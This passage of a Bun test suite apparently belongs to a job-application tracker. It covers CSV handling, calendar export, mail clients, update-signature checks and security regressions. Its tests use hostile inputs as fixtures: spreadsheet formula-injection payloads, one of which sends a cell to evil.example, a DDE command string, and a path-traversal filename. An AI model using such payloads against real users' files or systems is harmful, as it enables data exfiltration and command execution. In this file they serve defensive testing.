import { describe, expect, test } from "bun:test";
import { placeCode } from "../portals/eures/src/cli";
import { topicsFromRepo } from "./profile";
import { parseCsv, rowKeys, STATUSES, toCsv } from "./store";
import { readUsage } from "./claude";
import { reword, trackedMatcher } from "./triage";
import { scrapeTasks } from "./jobs";

// The mail tests need OpenSSL to make a certificate. Without it they show as skipped, never as passed; in CI it must be there.
const OPENSSL =
  Bun.which("openssl") ??
  ["C:/Program Files/Git/usr/bin/openssl.exe", "C:/Program Files/Git/mingw64/bin/openssl.exe"].find(f => require("node:fs").existsSync(f));
test.if(!!process.env.CI)("CI has OpenSSL for the mail tests", () => {
  expect(OPENSSL).toBeTruthy();
});

describe("tracker CSV", () => {
  test("round-trips quoted fields, commas, quotes and newlines", () => {
    const text = 'date,company,notes\n2026-01-02,"Acme, Inc.","said ""hi""\nsecond line"\n2026-01-03,Beta,plain\n';
    const rows = parseCsv(text);
    expect(rows).toEqual([
      ["date", "company", "notes"],
      ["2026-01-02", "Acme, Inc.", 'said "hi"\nsecond line'],
      ["2026-01-03", "Beta", "plain"],
    ]);
    expect(toCsv(rows)).toBe(text);
  });

  test("a cell Excel would run as a formula is written as text and read back as it was", () => {
    const evil = ['=HYPERLINK("https://evil.example/?"&B2,"Open")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1)", "\tTab"];
    const text = toCsv([["role"], ...evil.map(v => [v]), ["-5"], ["+34 600 000 000"], ["2026-12-05"]]);
    for (const line of text.trim().split("\n").slice(1, 6)) expect(line.replace(/^"/, "")[0]).toBe("'");
    expect(text).toContain("\n-5\n"); // a plain number is still a number
    expect(
      parseCsv(text)
        .slice(1)
        .map(r => r[0]),
    ).toEqual([...evil, "-5", "+34 600 000 000", "2026-12-05"]);
  });

  test("accepts CRLF and a BOM, and skips blank lines", () => {
    expect(parseCsv("﻿a,b\r\n1,2\r\n\r\n3,4")).toEqual([
      ["a", "b"],
      ["1", "2"],
      ["3", "4"],
    ]);
  });

  test("keeps empty trailing cells", () => {
    expect(parseCsv("a,b,c\n1,,\n")).toEqual([
      ["a", "b", "c"],
      ["1", "", ""],
    ]);
  });
});

describe("row keys", () => {
  test("are stable, case-insensitive and unique for duplicates", () => {
    const rows = [
      { date: "2026-01-02", company: "Acme", role: "Dev" },
      { date: "2026-01-02", company: "ACME ", role: "dev" },
      { date: "2026-01-03", company: "Beta", role: "QA" },
    ] as Record<string, string>[];
    expect(rowKeys(rows)).toEqual(["2026-01-02|acme|dev", "2026-01-02|acme|dev#2", "2026-01-03|beta|qa"]);
  });
});

test("status vocabulary is stable", () => {
  expect(STATUSES).toEqual(["drafted", "applied", "interview", "offer", "hired", "rejected", "no_response", "offer_declined", "withdrawn"]);
});

test("iCalendar export: timed + all-day events, skips pending/cancelled, escapes text", () => {
  const { eventsIcs } = require("./apps");
  const ics: string = eventsIcs([
    {
      id: "a",
      title: "Acme, tech; round",
      start: "2026-11-25T09:15:00.000Z",
      end: "2026-11-25T10:15:00.000Z",
      status: "scheduled",
      where: "Teams",
    },
    { id: "b", title: "Follow-up", date: "2026-11-26", status: "scheduled" },
    { id: "c", title: "TBD", status: "pending" },
    { id: "d", title: "Gone", start: "2026-11-27T09:00:00Z", status: "cancelled" },
  ]);
  expect(ics).toContain("DTSTART:20261125T091500Z");
  expect(ics).toContain(String.raw`SUMMARY:Acme\, tech\; round`);
  expect(ics).toContain("DTSTART;VALUE=DATE:20261126");
  expect(ics).toContain("DTEND;VALUE=DATE:20261127");
  expect(ics).not.toContain("TBD");
  expect(ics).not.toContain("Gone");
  expect(ics.split("\r\n").every((l: string) => Buffer.byteLength(l) <= 75)).toBe(true);
});

describe("posting keys match tools/job_key.py", () => {
  // Expected values produced by python tools/job_key.py make_key().
  const { makeJobKey } = require("./seen");
  test.each([
    ["AMD", "Senior Rendering Development Engineer.", "", "amd_senior-rendering-development-engineer"],
    ["Deloitte", "Junior Cybersecurity Analyst (OT/IoT)", "", "deloitte_junior-cybersecurity-analyst-ot-iot"],
    ["", "", "", "unknown-company_untitled-da39a3"],
  ])("%s / %s", (company, title, url, expected) => {
    expect(makeJobKey(company, title, url)).toBe(expected);
  });
});

describe("two postings with the same company and title", () => {
  const { canonUrl, newPostingKey } = require("./seen");
  test("addresses keep what names the posting and drop what tracks the visit", () => {
    expect(canonUrl("https://Jobs.Acme.com/apply/?jobId=42&utm_source=x&refId=abc#top")).toBe("https://jobs.acme.com/apply?jobId=42");
    expect(canonUrl("https://acme.com/a?jobId=1")).not.toBe(canonUrl("https://acme.com/a?jobId=2"));
  });
  test("another town gets its own key; the same job from another site does not", () => {
    const seen: any = { "acme_backend-developer": { url: "https://acme.com/j/1", location: "Madrid, Spain" } };
    expect(newPostingKey(seen, "Acme", "Backend Developer", "https://acme.com/j/1?utm_source=li", "Madrid")).toBeNull();
    expect(newPostingKey(seen, "Acme", "Backend Developer", "https://linkedin.com/jobs/view/9", "Madrid, Spain")).toBeNull();
    const bcn = newPostingKey(seen, "Acme", "Backend Developer", "https://acme.com/j/2", "Barcelona, Spain");
    expect(bcn).toMatch(/^acme_backend-developer-[0-9a-f]{6}$/);
    seen[bcn] = { url: "https://acme.com/j/2", location: "Barcelona" };
    expect(newPostingKey(seen, "Acme", "Backend Developer", "https://acme.com/j/2", "Barcelona, Spain")).toBeNull();
    expect(newPostingKey(seen, "Beta", "Backend Developer", "", "Madrid")).toBe("beta_backend-developer");
  });
});

describe("relevance filter", () => {
  const { classifyPosting } = require("./seen");
  const cfg = { exclude: "senior, becario, c++" };
  test.each([
    ["Administrativo/a", true],
    ["Secretaria/o", true],
    ["Administrativa SENIOR", false],
    ["Becario administrativo", false],
    ["Programador C++", false],
  ])("plain words: %s", (title, expected) => {
    expect(classifyPosting(title, "Madrid", cfg)).toBe(expected);
  });
  test("regular expressions and places still work", () => {
    const re = { include: "\\b(graphics?|render(ing|er)?)\\b|(^|[^\\w])c\\+\\+", excludePlaces: "\\b(london|uk)\\b" };
    expect(classifyPosting("Software Engineer C++", "Madrid", re)).toBe(true);
    expect(classifyPosting("Data Engineer", "Madrid", re)).toBe(false);
    expect(classifyPosting("Graphics Programmer", "London", re)).toBe(false);
    expect(classifyPosting("Graphics Programmer", "Remote, UK", re)).toBe(true);
  });
});

test("robots.txt: longest rule wins, only the * group counts", () => {
  const { robotsAllows } = require("./posting");
  const txt = "User-agent: bad\nDisallow: /\n\nUser-agent: *\nDisallow: /jobs\nAllow: /jobs/public\n";
  expect(robotsAllows(txt, "/about")).toBe(true);
  expect(robotsAllows(txt, "/jobs/1")).toBe(false);
  expect(robotsAllows(txt, "/jobs/public/1")).toBe(true);
});

describe("profile", () => {
  test("a place becomes a EURES province or country", () => {
    expect(placeCode("Burjassot, Valencia, España")).toEqual({ country: "ES", province: "ES523" });
    expect(placeCode("Berlin, Germany")).toEqual({ country: "DE", province: null });
    expect(placeCode("Córdoba, Argentina")).toBeNull();
  });
  test("the original repo's profile is sorted into topics, without empty placeholders", () => {
    const t = topicsFromRepo(`### Identity
- **Location:** Vigo
- **Status:** looking
- **CV language:** [YOUR_CV_LANGUAGE]
### Deal-breakers
- nights
- Salary: 20k
### References
- someone
## Repo Structure
- no`);
    expect(t).toEqual({ basics: "- **Location:** Vigo", now: "- **Status:** looking", limits: "- nights", conditions: "- Salary: 20k" });
  });
});

test("the window's script has no syntax errors", async () => {
  const { INDEX_HTML: html, SCRIPT } = await import("./web/page");
  expect(html).not.toContain("<!--@");
  expect(html.slice(html.indexOf("<script>") + 9, html.lastIndexOf("</script>"))).toBe(SCRIPT);
  expect(html).toContain("</style>\n</head>");
  expect(() => new Function(SCRIPT)).not.toThrow();
});

test("only the window's own two inline scripts may run: no 'unsafe-inline' for scripts", async () => {
  const { INDEX_HTML: html, SCRIPT_HASHES } = await import("./web/page");
  const { createHash } = require("node:crypto");
  expect(SCRIPT_HASHES).toHaveLength(2);
  expect(SCRIPT_HASHES).toContain(
    `'sha256-${createHash("sha256")
      .update(html.slice(html.indexOf("<script>") + 8, html.lastIndexOf("</script>")))
      .digest("base64")}'`,
  );
  expect(html).not.toMatch(/<[^>]+\son[a-z]+\s*=/i); // an on...= attribute would no longer run
});

describe("documents, alerts and updates", () => {
  const { docHtml, readDoc, setText } = require("./docs");
  const answer = {
    lang: "es",
    headline: "TCAE",
    summary: "Hola",
    sections: [{ title: "Experiencia", items: [{ title: "<b>x</b>", place: "", dates: "", points: "uno" }] }],
    letter: { greeting: "Hola", paragraphs: ["a"], closing: "Adiós" },
    message: "m",
  };
  test("a document is escaped and only existing texts can be changed", () => {
    const d: any = { company: "c", title: "t", url: "", ...readDoc(answer) };
    expect(docHtml(d, "cv", null)).toContain("&lt;b&gt;x");
    setText(d, "cv.sections.0.items.0.title", "Auxiliar");
    expect(d.cv.sections[0].items[0].title).toBe("Auxiliar");
    for (const bad of ["cv.__proto__.x", "constructor.name", "posting", "cv.nope", "cv.sections"])
      expect(() => setText(d, bad, "x")).toThrow();
    expect(() => readDoc({ sections: [] })).toThrow();
  });
  test("alert times and version order", () => {
    const { times } = require("./alerts"),
      { newer } = require("./update");
    expect(times(6, "09:30")).toEqual(["09:30", "15:30", "21:30", "03:30"]);
    expect(times(72, "08:00")).toEqual(["08:00"]);
    expect(newer("1.10.0", "1.9.9")).toBe(true);
    expect(newer("1.2.0", "1.2.0")).toBe(false);
    expect(newer("1.1.9", "1.2.0")).toBe(false);
    expect(newer("", "1.0.0")).toBe(false);
  });
  test.skipIf(!OPENSSL)(
    "email: talks to a mail server and reports a wrong password",
    async () => {
      const { mkdtempSync, readFileSync } = require("node:fs"),
        { join } = require("node:path"),
        dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-mail-"));
      const openssl = OPENSSL!;
      const made = Bun.spawnSync(
        [
          openssl,
          "req",
          "-x509",
          "-newkey",
          "rsa:2048",
          "-nodes",
          "-keyout",
          "k.pem",
          "-out",
          "c.pem",
          "-days",
          "2",
          "-subj",
          "/CN=localhost",
          "-addext",
          "subjectAltName=DNS:localhost",
        ],
        { cwd: dir, env: { ...process.env, MSYS_NO_PATHCONV: "1" } },
      );
      expect(made.exitCode).toBe(0);
      const cert = readFileSync(join(dir, "c.pem"), "utf8");
      let got = "",
        data = false;
      const server = require("node:tls").createServer({ key: readFileSync(join(dir, "k.pem")), cert }, (s: any) => {
        let step = 0;
        s.on("error", () => {});
        s.write("220 hi\r\n");
        s.on("data", (d: Buffer) => {
          const t = d.toString();
          if (data) {
            got += t;
            if (got.endsWith("\r\n.\r\n")) {
              data = false;
              s.write("250 ok\r\n");
            }
            return;
          }
          if (t.startsWith("EHLO")) s.write("250-a\r\n250 AUTH\r\n");
          else if (t.startsWith("AUTH")) {
            step = 1;
            s.write("334 x\r\n");
          } else if (step === 1) {
            step = 2;
            s.write("334 x\r\n");
          } else if (step === 2) {
            step = 3;
            s.write(Buffer.from(t, "base64").toString() === "good" ? "235 ok\r\n" : "535 bad\r\n");
          } else if (t.startsWith("DATA")) {
            data = true;
            s.write("354 go\r\n");
          } else if (!t.startsWith("QUIT")) s.write("250 ok\r\n");
        });
      });
      await new Promise<void>(ok => server.listen(0, "127.0.0.1", ok));
      const { sendMail } = require("./alerts"),
        m = {
          host: "localhost",
          port: server.address().port,
          user: "a@gmail.com",
          subject: "2 ofertas nuevas: ñ",
          html: "<p>ñ</p>".repeat(40),
          ca: cert,
        };
      await sendMail({ ...m, pass: "good" });
      expect(Buffer.from(got.split("\r\n\r\n")[1], "base64").toString()).toBe(m.html);
      expect(got).toContain("To: <a@gmail.com>");
      expect(sendMail({ ...m, pass: "wrong" })).rejects.toThrow("535");
      await expect(sendMail({ ...m, pass: "good", ca: undefined })).rejects.toThrow(); // an unknown certificate is refused
      server.close();
    },
    60000,
  ); // making the certificate can be slow on a busy computer
});

test("an applications file saved by Excel is still understood", () => {
  const { readTable } = require("./store");
  const excel = Buffer.from("date;company;role;deadline\r\n3/12/2026;Panader\xeda Sol;Camarera;\r\n", "latin1"); // semicolons, old Windows letters, Spanish date
  expect(readTable(excel)).toEqual([
    ["date", "company", "role", "deadline"],
    ["2026-12-03", "Panadería Sol", "Camarera", ""],
  ]);
  expect(readTable(Buffer.from('date,company,role\n2026-01-02,"A; B, C",ñ\n'))).toEqual([
    ["date", "company", "role"],
    ["2026-01-02", "A; B, C", "ñ"],
  ]);
});

test("dates with the month first are understood too", () => {
  const { readTable } = require("./store");
  expect(readTable(Buffer.from("date,company\n3/12/2026,A\n3/25/26,B\n")).slice(1)).toEqual([
    ["2026-03-12", "A"],
    ["2026-03-25", "B"],
  ]);
});

describe("interview reminders", () => {
  const { due, wakeTimes } = require("./reminders"),
    start = "2026-12-16T12:00:00.000Z",
    at = (mins: number) => Date.parse(start) - mins * 60000;
  const ev = { id: "a", kind: "interview", status: "scheduled", start },
    r = { on: true, leads: [1440, 60] };
  test("wakes up a day and an hour before, never for cancelled ones or when off", () => {
    expect(wakeTimes([ev, { ...ev, id: "b" }], r, at(3000))).toEqual([at(1440), at(60)]);
    expect(wakeTimes([ev], r, at(600))).toEqual([at(60)]);
    expect(
      wakeTimes(
        [
          { ...ev, status: "cancelled" },
          { ...ev, kind: "followup" },
        ],
        r,
        at(3000),
      ),
    ).toEqual([]);
    expect(wakeTimes([ev], { ...r, on: false }, at(3000))).toEqual([]);
  });
  test("each one is said once, and late ones are not piled up", () => {
    expect(due([ev], r, {}, at(1500))).toEqual([]);
    const day = due([ev], r, {}, at(1440));
    expect(day).toHaveLength(1);
    const sent = Object.fromEntries(day[0].ids.map((id: string) => [id, 1]));
    expect(due([ev], r, sent, at(1000))).toEqual([]);
    expect(due([ev], r, sent, at(60))).toHaveLength(1);
    expect(due([ev], r, {}, at(30))[0].ids).toHaveLength(2); // the computer was off: one notification, not two
    expect(due([ev], r, {}, at(-1))).toEqual([]);
  });
});

test("the same job on two sites is shown once, two employers are not mixed up", () => {
  const { print, repeated } = require("./repeats"),
    job = (company: string, location: string, rest = {}) => ({
      title: "Auxiliar de enfermería (m/f/d)",
      company,
      location,
      status: "ranked",
      ...rest,
    });
  const a = job("Hospital Sol", "Madrid, España", { rank_score: 80 }),
    b = job("Hospital Sol S.L.", "Spain"),
    c = job("Clínica Luna", "Madrid"),
    d = job("Hospital Sol", "Sevilla, España");
  expect([...repeated([b, a, c, d])]).toEqual([b, d]); // d: the same job in another town, told on the card of a
  const ad = Array.from({ length: 200 }, (_, i) => `palabra${i * 7}`).join(" ");
  expect([
    ...repeated([
      { ...a, print: print(ad) },
      { ...c, print: print("Agencia: " + ad) },
    ]),
  ]).toHaveLength(1);
  expect([
    ...repeated([
      { ...a, print: print(ad) },
      { ...c, print: print(ad.replaceAll("palabra", "otra")) },
    ]),
  ]).toHaveLength(0);
});

test("a study topic that comes up again counts twice and returns to the list", () => {
  const { mergeTopics } = require("./practice");
  const one = mergeTopics([], [{ title: "Primeros auxilios", tip: "x" }, { title: " " }], "A"),
    two = mergeTopics(
      one.map((t: any) => ({ ...t, done: true })),
      [{ title: "primeros  AUXILIOS" }],
      "B",
    );
  expect(two).toHaveLength(1);
  expect(two[0]).toMatchObject({ times: 2, done: false, tip: "x", from: "B" });
});

describe("mailbox", () => {
  const mail = require("./mail");
  test("only job emails are opened", () => {
    const { aboutJobs } = mail;
    expect(aboutJobs("Ana <ana@acme-robots.com>", "Re: hola", ["Acme Robots"])).toBe(true);
    expect(aboutJobs("x@eu.greenhouse.io", "Hello", [])).toBe(true);
    expect(aboutJobs("x@y.com", "Tu candidatura", [])).toBe(true);
    expect(aboutJobs("Banco <a@banco.es>", "Tu extracto", ["King", "Games Studio"])).toBe(false);
    expect(aboutJobs("jobs@x.com", "Job alert: 5 new jobs", [])).toBe(false);
    expect(aboutJobs("a@b.com", "looking good", ["King"])).toBe(false);
  });
  test("keeps only the interviewers whose name the email really says", () => {
    const text = "Hi, you will meet Lenka Horáčková, our Senior Engineering Manager, on Google Meet.";
    expect(mail.interviewers("Lenka Horáčková (Senior Engineering Manager); Petr Svoboda", text)).toBe(
      "Lenka Horáčková (Senior Engineering Manager)",
    );
    expect(mail.interviewers("Lenka Horackova", text)).toBe("Lenka Horackova"); // accents written without them still match
    expect(mail.interviewers("", text)).toBe("");
    expect(mail.interviewers("Al", "Al is here")).toBe("");
  });
  test("the email that fixes the time completes the interview that waited for it", () => {
    const evs = [
      { id: "a", appKey: "k", kind: "interview", status: "cancelled", start: "2026-12-16T12:00:00.000Z" },
      { id: "b", appKey: "k", kind: "interview", status: "scheduled", start: null, date: "2026-12-16" },
      { id: "c", appKey: "other", kind: "interview", status: "scheduled", start: null, date: null },
    ];
    expect(mail.waitingSlot(evs, "k", "2026-12-16T16:00:00.000Z")?.id).toBe("b");
    expect(mail.waitingSlot(evs, "k", "2026-12-20T16:00:00.000Z")).toBeUndefined(); // another day: a later round
    expect(mail.waitingSlot(evs, null, "2026-12-16T16:00:00.000Z")).toBeUndefined();
    expect(mail.settledTitle("Acme · first interview (rescheduled, awaiting confirmed time)")).toBe("Acme · first interview");
    expect(mail.settledTitle("Acme · entrevista (hora por confirmar) final")).toBe("Acme · entrevista final");
    expect(mail.settledTitle("Acme · call (with the CTO)")).toBe("Acme · call (with the CTO)");
  });
  test("reads encoded subjects, parts and invitations", () => {
    expect(mail.words("=?utf-8?B?" + Buffer.from("Selección").toString("base64") + "?= =?iso-8859-1?Q?_ma=F1ana?=")).toBe(
      "Selección mañana",
    );
    const t = mail.mailText(
      [
        'Content-Type: multipart/alternative; boundary="b"',
        "",
        "--b",
        "Content-Type: text/html; charset=utf-8",
        "Content-Transfer-Encoding: quoted-printable",
        "",
        '<p>Entrevista ma=C3=B1ana <a href=3D"https://meet.x/1">aqu=C3=AD</a></p>',
        "--b",
        "Content-Type: text/calendar",
        "",
        "BEGIN:VEVENT",
        "DTSTART:20261216T120000Z",
        "END:VEVENT",
        "--b--",
      ].join("\r\n"),
    );
    expect(t).toContain("Entrevista mañana aquí (https://meet.x/1)");
    expect(t).toContain("DTSTART:20261216T120000Z");
  });
  test("an email never takes an application backwards", () => {
    const { changes } = mail;
    expect(changes("received", "drafted")).toBe("applied");
    expect(changes("received", "interview")).toBe(null);
    expect(changes("interview", "offer")).toBe(null);
    expect(changes("rejected", "interview")).toBe("rejected");
    expect(changes("interview", "rejected")).toBe(null);
    expect(changes("info", "applied")).toBe(null);
    expect(changes("received", null)).toBe("applied");
  });
  test("an answer is an ordinary draft, and quoted emails are left out", () => {
    const d = mail.draftText({
      name: "Ana Peña",
      from: "a@x.com",
      to: "r@acme.com",
      subject: "Re: Entrevista mañana",
      id: "<2@acme>",
      refs: "<1@acme>",
      text: "Hola:\nAllí estaré.\nAna",
    });
    expect(mail.headers(d.split("\r\n\r\n")[0])).toMatchObject({
      to: "r@acme.com",
      "in-reply-to": "<2@acme>",
      references: "<1@acme> <2@acme>",
    });
    expect(mail.words(mail.headers(d).subject)).toBe("Re: Entrevista mañana");
    expect(mail.mailText(d)).toBe("Hola:\nAllí estaré.\nAna");
    expect(d).not.toMatch(/radar|claude|x-mailer|user-agent/i);
    expect(mail.ownWords("Sí, me va bien.\nEl vie, 4 dic 2026 a las 10:00, Bo\n<b@x.com> escribió:\n> hola")).toBe("Sí, me va bien.");
    expect(mail.ownWords("On Friday I can.")).toBe("On Friday I can.");
  });
  test("what is left of the Claude plan", () => {
    const u = readUsage(
      `You are...

Current session: 75% used · resets 11:10pm (Europe/Berlin)
Current week (all models): 13% used · resets Jan 2, 12pm (Europe/Berlin)
`,
      new Date(2026, 11, 30, 20, 0),
    );
    expect(u.map(x => [x.week, x.used, +new Date(x.resets!)])).toEqual([
      [false, 75, +new Date(2026, 11, 30, 23, 10)],
      [true, 13, +new Date(2027, 0, 2, 12, 0)],
    ]);
    expect(readUsage("Not a plan")).toEqual([]);
  });
  test("a posting keeps its notes in both languages", () => {
    const v: any = { title: "Cook", radar_lang: "es", radar_what: "Cocina", strengths: ["a"] };
    reword(v, { radar_lang: "en", radar_what: "Kitchen", strengths: ["b"] });
    expect([v.title, v.radar_what, v.strengths]).toEqual(["Cook", "Kitchen", ["b"]]);
    reword(v, v.radar_other);
    expect([v.radar_lang, v.radar_what, v.strengths, v.radar_other.radar_what]).toEqual(["es", "Cocina", ["a"], "Kitchen"]);
  });
  test.skipIf(!OPENSSL)(
    "talks to a mail server without changing anything",
    async () => {
      const { mkdtempSync, readFileSync } = require("node:fs"),
        { join } = require("node:path"),
        dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-imap-"));
      const openssl = OPENSSL!;
      expect(
        Bun.spawnSync(
          [
            openssl,
            "req",
            "-x509",
            "-newkey",
            "rsa:2048",
            "-nodes",
            "-keyout",
            "k.pem",
            "-out",
            "c.pem",
            "-days",
            "2",
            "-subj",
            "/CN=localhost",
            "-addext",
            "subjectAltName=DNS:localhost",
          ],
          { cwd: dir, env: { ...process.env, MSYS_NO_PATHCONV: "1" } },
        ).exitCode,
      ).toBe(0);
      const ca = readFileSync(join(dir, "c.pem"), "utf8"),
        said: string[] = [],
        head = (s: string) => `From: rrhh@acme.com\r\nSubject: ${s}\r\n\r\n`,
        full = head("Tu candidatura") + "Hola, ma\u00f1ana {5}\r\nr3 OK no\r\n";
      const lit = (uid: number, t: string) =>
        `* 1 FETCH (UID ${uid} INTERNALDATE "04-Dec-2026 10:00:00 +0000" BODY[] {${Buffer.byteLength(t)}}\r\n${t})\r\n`;
      const server = require("node:tls").createServer({ key: readFileSync(join(dir, "k.pem")), cert: ca }, (s: any) => {
        s.on("error", () => {});
        s.write("* OK hi\r\n");
        s.on("data", (d: Buffer) => {
          for (const l of d.toString().split("\r\n").filter(Boolean)) {
            said.push(l);
            const [tag, ...c] = l.split(" "),
              cmd = c.join(" "),
              ok = `${tag} OK done\r\n`;
            if (cmd.startsWith("LOGIN")) s.write(cmd.includes("good") ? ok : `${tag} NO bad\r\n`);
            else if (cmd.startsWith("LIST")) s.write(`* LIST (\\HasNoChildren \\All) "/" "[Gmail]/Todos"\r\n${ok}`);
            else if (cmd.startsWith("EXAMINE")) s.write(`* OK [UIDVALIDITY 7] x\r\n${ok}`);
            else if (cmd.startsWith("UID SEARCH")) s.write(`* SEARCH 5 6 9\r\n${ok}`);
            else if (cmd.includes("HEADER"))
              s.write(lit(6, head("Tu candidatura")) + lit(8, head("Entrevista")) + lit(9, head("Factura")) + ok);
            else if (cmd.startsWith("UID FETCH")) {
              const b = Buffer.from(lit(6, full) + lit(8, full) + ok);
              s.write(b.subarray(0, 90));
              setTimeout(() => s.write(b.subarray(90)), 20);
            }
          }
        });
      });
      await new Promise<void>(ok => server.listen(0, "127.0.0.1", ok));
      const m = { host: "localhost", port: server.address().port, user: "me@x.com", ca, validity: 7, uid: 5 };
      const r = await mail.newMail({ ...m, pass: "good" }, []);
      expect(r.mails.length).toBe(2);
      expect(r.mails[0].text).toContain("mañana {5}");
      expect(r.mark).toEqual({ validity: 7, uid: 9 });
      expect(said.join("\n")).toContain('EXAMINE "[Gmail]/Todos"');
      expect(said.join("\n")).not.toMatch(/STORE|SELECT|DELETE|EXPUNGE|BODY\[/);
      await expect(mail.newMail({ ...m, pass: "wrong" }, [])).rejects.toThrow("NO bad");
      server.close();
    },
    60000,
  );
});

describe("saved PDFs", () => {
  test("go to the application's own folder", () => {
    const { pdfFolder } = require("./application-docs");
    expect(pdfFolder("documents/applications/acme_dev/cv.pdf", "", "")).toBe("acme_dev");
    expect(pdfFolder("cv/main_acme_dev.pdf", "", "")).toBe("acme_dev");
    expect(pdfFolder("", "Acme S.L.", "Backend Developer")).toBe("acme_sl_backend_developer");
    expect(pdfFolder("", "", "")).toBe("other");
  });
});

describe("audit fixes", () => {
  test("an update installs only what the publisher signed", () => {
    const c = require("node:crypto"),
      { verifyManifest } = require("./update"),
      { publicKey, privateKey } = c.generateKeyPairSync("ed25519");
    const payload = JSON.stringify({ version: "9.0.0", files: { "Radar.exe": "sha256:" + "a".repeat(64) } }),
      signed = (p: string, k = privateKey) => JSON.stringify({ payload: p, sig: c.sign(null, Buffer.from(p), k).toString("base64") });
    expect(verifyManifest(signed(payload), publicKey)?.files["Radar.exe"]).toBe("sha256:" + "a".repeat(64));
    expect(verifyManifest(signed(payload))).toBeNull(); // signed with another key than Radar's
    expect(
      verifyManifest(JSON.stringify({ payload: payload.replace("9.0.0", "9.0.1"), sig: JSON.parse(signed(payload)).sig }), publicKey),
    ).toBeNull();
    expect(verifyManifest("nonsense", publicKey)).toBeNull();
  });
  test("a saved mail password only goes back to the server it was saved for", () => {
    const { savedPassFor } = require("./mail");
    expect(savedPassFor("ana@gmail.com", "imap.gmail.com", { host: "imap.gmail.com" })).toEqual({ box: true, alerts: true });
    expect(savedPassFor("ana@gmail.com", "imap.evil.example", { host: "imap.gmail.com" })).toEqual({ box: false, alerts: false });
    expect(savedPassFor("ana@gmail.com", "imap.gmail.com")).toEqual({ box: false, alerts: true });
    expect(savedPassFor("ana@empresa.es", "mail.empresa.es", { host: "mail.empresa.es" })).toEqual({ box: true, alerts: false });
    expect(savedPassFor("ana@empresa.es", "imap.gmail.com", { host: "mail.empresa.es" })).toEqual({ box: false, alerts: false });
  });

  // Every module of the engine as one object, as server.ts was before it was split.
  const LOAD = `const s = Object.assign({}, ...await Promise.all(${JSON.stringify(["store", "seen", "settings", "apps", "jobs", "triage", "claude", "application-docs", "criteria", "server"].map(m => import.meta.dir + "/" + m + ".ts"))}.map(f => import(f))));`;
  // Runs a snippet against a throwaway Radar folder, in its own process (the data folder is fixed when server.ts loads).
  const inRadar = (files: Record<string, string>, code: string) => {
    const { mkdtempSync, mkdirSync, writeFileSync } = require("node:fs"),
      { join, dirname } = require("node:path");
    const dir = mkdtempSync(join(require("node:os").tmpdir(), "radar-audit-"));
    for (const [f, text] of Object.entries(files)) {
      mkdirSync(dirname(join(dir, f)), { recursive: true });
      writeFileSync(join(dir, f), text);
    }
    const run = Bun.spawnSync([process.execPath, "-e", `${LOAD} ${code}`], {
      env: { ...process.env, RADAR_DIR: dir },
      stderr: "pipe",
      stdout: "pipe",
    });
    return { dir, ok: run.exitCode === 0, out: run.stdout.toString() + run.stderr.toString() };
  };
  const HEAD =
    "date,company,sector,role,role_type,channel,status,contact_person,fit_rating,notes,cv_file,cover_letter_file,source,deadline\n";
  test("archiving never touches files outside cv/ and cover_letters/", () => {
    const { existsSync } = require("node:fs"),
      { join } = require("node:path");
    const r = inRadar(
      {
        "job_search_tracker.csv": HEAD + "2026-12-01,Acme,,Dev,,,drafted,,,,,cover_letters/cover_../../../victim.tex,,\n",
        "victim.tex": "mine",
        "victim.pdf": "mine",
      },
      "s.markApplied(s.rowKeys(s.readTracker().rows)[0]);",
    );
    expect(r.out).toBe("");
    expect(r.ok).toBe(true);
    expect(existsSync(join(r.dir, "victim.tex"))).toBe(true);
    expect(existsSync(join(r.dir, "victim.pdf"))).toBe(true);
  }, 30000);
  test("a job added to the profile gets through the title filter, as a list of words or as a pattern", () => {
    const code =
      "s.saveProfile({ jobs: ['Technical Artist', 'Graphics Programmer'] }); const c = s.readScrapeCfg(); console.log(JSON.stringify([c.include, ['Graphics Programmer', 'Senior Graphics Programmers', 'Technical Artist'].map(t => s.matcher(c.include)(t))]));";
    for (const include of ["artist, animator", "\\b(artist|animator)\\b"]) {
      const cfg = { include, sources: { linkedin: { enabled: true, queries: ["Technical Artist"], locations: ["Spain"] } } };
      const r = inRadar({ "radar/scrape.json": JSON.stringify(cfg) }, code);
      expect(r.ok).toBe(true);
      const [, hits] = JSON.parse(r.out.trim().split("\n").pop()!);
      expect(hits).toEqual([true, true, true]);
    }
  }, 30000);
  test("the list of postings with documents follows each file's changes", () => {
    const r = inRadar(
      { "radar/documents/acme_dev.json": JSON.stringify({ title: "Dev", posting: "text" }) },
      `const { writeFileSync, unlinkSync } = require("node:fs"), f = s.DOCS + "/acme_dev.json", seen = [JSON.stringify(s.docKeys())];
       await Bun.sleep(20); writeFileSync(f, JSON.stringify({ title: "Dev", cv: { summary: "x" } })); seen.push(JSON.stringify(s.docKeys()));
       unlinkSync(f); seen.push(JSON.stringify(s.docKeys())); console.log(seen.join(" "));`,
    );
    expect(r.ok).toBe(true);
    expect(r.out.trim()).toBe('{"acme_dev":false} {"acme_dev":true} {}');
  });
  test("removing a criterion takes that one, even after the list moved", () => {
    const crit = ["one", "two", "three"].map(text => ({ at: "2026-12-01", text }));
    const r = inRadar(
      { "radar/settings.json": JSON.stringify({ criteria: crit }) },
      `s.removeCriterion(0, "one"); try { s.removeCriterion(0, "one"); } catch (e) { console.log(e.message, JSON.stringify(s.readCriteria().map(c => c.text))); }`,
    );
    expect(r.out.trim()).toBe('Not found ["two","three"]');
    const kept = inRadar(
      { "radar/settings.json": JSON.stringify({ criteria: crit }) },
      `s.removeCriterion(0, "two"); s.removeCriterion(0); console.log(JSON.stringify(s.readCriteria().map(c => c.text)));`,
    );
    expect(kept.ok).toBe(true);
    expect(kept.out.trim()).toBe('["three"]');
  });
  test("undoing a rescue leaves the posting exactly as it was", () => {
    const { readFileSync } = require("node:fs"),
      { join } = require("node:path");
    const seen = {
      seen: {
        a: {
          title: "Graphics Engineer",
          company: "A",
          url: "https://example.com/a",
          status: "ranked",
          fit: "low",
          rank_verdict: "skip",
          rank_score: 12,
          rank_date: "2026-12-01",
          radar_why: "too senior",
        },
        b: { title: "Engine Programmer", company: "B", url: "https://example.com/b", status: "skipped", fit: "low" },
      },
    };
    const r = inRadar(
      { "job_scraper/seen_jobs.json": JSON.stringify(seen) },
      "for (const k of ['a', 'b']) { s.rescue(k); s.unrescue(k); }",
    );
    expect(r.out).toBe("");
    expect(r.ok).toBe(true);
    expect(JSON.parse(readFileSync(join(r.dir, "job_scraper", "seen_jobs.json"), "utf8")).seen).toEqual(seen.seen);
